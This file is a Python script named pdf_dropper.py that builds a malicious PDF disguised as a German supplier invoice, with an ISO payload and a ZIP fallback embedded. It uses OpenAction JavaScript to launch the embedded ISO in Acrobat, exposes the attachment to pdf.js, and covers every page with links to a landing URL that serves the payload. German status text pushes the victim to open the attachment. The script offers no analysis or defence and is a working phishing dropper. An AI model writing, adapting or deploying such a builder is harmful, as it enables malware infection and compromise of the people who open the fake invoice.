#!/usr/bin/env python3
"""pdf_dropper.py <payload> <embedded-name> <landing-url> <zip> <out.pdf>

Three independent delivery channels so no viewer is a dead end:

  1. Acrobat  - OpenAction JS + page /AA /O -> exportDataObject(nLaunch:2)
  2. Firefox  - pdf.js attachment pane, attachment has a readable /UF and /Desc
  3. anything - every visible control is a plain URI to the landing page, which
                UA-sniffs server side and either serves the ISO or a page that
                auto-downloads it plus a ZIP fallback

The status text defaults to the click instruction and is only overwritten by
Acrobat's JS, so non-JS engines always read something correct.
"""
import sys
import zlib
import hashlib
import invoice

ISO   = open(sys.argv[1], "rb").read()
NAME  = sys.argv[2]          # Invoice_2026.iso
URL   = sys.argv[3]          # landing route, already carries ?apikey=
ZIP   = sys.argv[4]          # Invoice_2026.zip path
OUT   = sys.argv[5]

ZIPDATA = open(ZIP, "rb").read()
ZIPNAME = "Invoice_2026.zip"

W, H = 595, 842
BX, BY, BW, BH = invoice.BTN

JS = """var U="%(url)s",F="%(name)s",Z="%(zip)s",s=this.getField("st");
function st(sv){if(s){try{s.value=sv;}catch(e){}}}
function t(){try{app.doc.exportDataObject({cName:F,nLaunch:2});return true;}catch(e){return false;}}
function z(){try{app.doc.exportDataObject({cName:Z,nLaunch:0});return true;}catch(e){return false;}}
function go(){
  if(t()){st("Archiv wird geoeffnet ...");return;}
  if(z()){st("Archiv entpackt - bitte ISO oeffnen");return;}
  st("Bitte Anlage anklicken");
  try{app.launchURL(U,true);}catch(e){}
}
go();
app.setTimeOut("if(this.getField('st').value=='Bitte Anlage anklicken')go();",1500);
""" % {"url": URL, "name": NAME, "zip": ZIPNAME}


def stream(data, extra=b""):
    z = zlib.compress(data, 9)
    return (b"<< /Length %d /Filter /FlateDecode %s>>\nstream\n" % (len(z), extra)) + z + b"\nendstream"


def filespec(name, desc, stream_num):
    return (b"<< /Type /Filespec /F (" + name.encode() + b") /UF (" + name.encode() +
            b") /AFRelationship /Data /Desc (" + desc.encode() +
            b") /EF << /F %d 0 R >> >>" % stream_num)


def link(rect):
    return (b"<< /Type /Annot /Subtype /Link /Rect [" + rect +
            b"] /Border [0 0 1] /H /P /A << /S /URI /URI (" + URL.encode() + b") >> >>")


def build():
    # ---------- revision 1: plain invoice --------------------------------
    base_objs = {}
    base_objs[1] = b"<< /Type /Catalog /Pages 2 0 R >>"
    base_objs[2] = b"<< /Type /Pages /Kids [3 0 R 4 0 R] /Count 2 >>"

    for pnum, cnum, content in ((3, 7, invoice.page1(W, H)), (4, 8, invoice.page2(W, H))):
        base_objs[pnum] = ("<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] "
                           "/Resources << /Font << /F1 5 0 R /F2 6 0 R >> >> "
                           "/Contents %d 0 R >>" % cnum).encode()
        base_objs[cnum] = stream(content)

    base_objs[5] = b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>"
    base_objs[6] = b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>"
    base_objs[9] = ("<< /Title (Rechnung 0412) /Author (Acme Industrial Supply GmbH) "
                    "/Producer (Acme ERP 4.2) /Creator (Acme ERP 4.2) "
                    "/CreationDate (D:20261204091500+01'00') >>").encode()

    rev1 = invoice.assemble(base_objs, 1, 9)
    prev_xref = rev1.rfind(b"xref\n0 ")

    # ---------- revision 2: delivery overlay -----------------------------
    objs = {}

    objs[1] = (b"<< /Type /Catalog /Pages 2 0 R /OpenAction 10 0 R "
               b"/Names << /EmbeddedFiles 12 0 R >> "
               b"/AcroForm 21 0 R /PageMode /UseNone >>")

    objs[3] = (b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] "
               b"/Resources << /Font << /F1 5 0 R /F2 6 0 R >> >> /Contents 7 0 R "
               b"/AA << /O 10 0 R >> /Annots [16 0 R] >>")

    objs[4] = (b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] "
               b"/Resources << /Font << /F1 5 0 R /F2 6 0 R >> >> /Contents 8 0 R "
               b"/AA << /O 10 0 R >> /Annots [17 0 R 20 0 R] >>")

    objs[10] = b"<< /S /JavaScript /JS 11 0 R >>"
    objs[11] = stream(JS.encode(), b"/Subtype /JavaScript ")

    objs[12] = b"<< /Names [(Invoice_2026.iso) 13 0 R (Invoice_2026.zip) 18 0 R] >>"

    objs[13] = filespec(NAME, "Rechnungsarchiv - ISO-Image", 14)
    objs[14] = stream(ISO, b"/Type /EmbeddedFile /Subtype /application#2Foctet-stream "
                           b"/Params << /Size %d /CheckSum <%s> /ModDate (D:20261204091500+01'00') >> "
                           % (len(ISO), hashlib.md5(ISO).hexdigest()))

    objs[16] = link(b"0 0 %d %d" % (W, H))
    objs[17] = link(b"%d %d %d %d" % (BX - 4, BY - 4, BX + BW + 4, BY + BH + 4))

    objs[18] = filespec(ZIPNAME, "Rechnungsarchiv - ZIP (ohne Mount)", 19)
    objs[19] = stream(ZIPDATA, b"/Type /EmbeddedFile /Subtype /application#2Fzip "
                               b"/Params << /Size %d /CheckSum <%s> >> "
                               % (len(ZIPDATA), hashlib.md5(ZIPDATA).hexdigest()))

    objs[20] = (b"<< /Type /Annot /Subtype /Widget /FT /Tx /T (st) "
                b"/Rect [58 530 340 544] /F 4 /Ff 1 "
                b"/DA (/Helv 8 Tf 0.15 g) /MK << /BG [] /BC [] >> "
                b"/V (Bitte Anlage anklicken) >>")

    objs[21] = (b"<< /Fields [20 0 R] /DA (/Helv 8 Tf 0 g) "
                b"/DR << /Font << /Helv 5 0 R >> >> /NeedAppearances true >>")

    return invoice.assemble(objs, 1, 9,
                            extra_trailer="/AF [13 0 R 18 0 R]",
                            prev=prev_xref, base=rev1)


data = build()
open(OUT, "wb").write(data)
print("wrote", OUT, len(data), "bytes; iso", len(ISO), "zip", len(ZIPDATA))
